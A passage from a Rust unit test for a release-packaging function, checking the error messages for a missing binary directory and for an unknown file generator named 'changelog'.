    let inputs = Inputs {
        bin_dir: &work.path().join("missing"),
        notices: "",
        mtime: 0,
    };
    let gpg = Digest;
    let missing = package(&root, &inventory, "0.1.0", &inputs, work.path(), &gpg).unwrap_err();
    assert!(missing.to_string().contains("lt-app"), "{missing}");
    inventory
        .tarball
        .files
        .retain(|f| !f.from.starts_with("build:"));
    inventory.tarball.files[0].from = "generated:changelog".to_owned();
    let unknown = package(&root, &inventory, "0.1.0", &inputs, work.path(), &gpg).unwrap_err();
    assert_eq!(unknown.to_string(), "no generator named `changelog`");
}
